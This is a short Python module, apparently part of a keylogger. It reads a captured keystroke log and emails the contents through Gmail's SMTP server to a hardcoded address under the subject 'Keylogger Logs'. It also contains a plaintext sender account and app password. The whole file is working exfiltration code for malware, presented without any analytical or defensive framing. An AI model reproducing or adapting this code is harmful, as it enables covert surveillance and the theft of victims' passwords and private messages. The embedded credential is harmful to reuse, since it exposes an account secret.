import smtplib, ssl
from email.mime.text import MIMEText
from email.mime.multipart import MIMEMultipart
from utils import get_log_path
import os

SENDER_EMAIL = "keylogcrab@gmail.com"
APP_PASSWORD = "wari qkjz gzxk wqge"   # 16 chars from Google
RECEIVER_EMAIL = "keylogcrab@gmail.com"  # wherever you want logs

def send_log_via_gmail():
    log_file = get_log_path()
    if not os.path.exists(log_file):
        return
    
    with open(log_file, "r") as f:
        log_content = f.read()
    
    # Email content
    message = MIMEMultipart()
    message["From"] = SENDER_EMAIL
    message["To"] = RECEIVER_EMAIL
    message["Subject"] = "Keylogger Logs"
    
    message.attach(MIMEText(f"Here are the logs:\n\n{log_content}", "plain"))
    
    try:
        context = ssl.create_default_context()
        with smtplib.SMTP_SSL("smtp.gmail.com", 465, context=context) as server:
            server.login(SENDER_EMAIL, APP_PASSWORD)
            server.sendmail(SENDER_EMAIL, RECEIVER_EMAIL, message.as_string())
        print("✅ Logs sent successfully via Gmail")
    except Exception as e:
        print(f"❌ Failed to send logs: {e}")
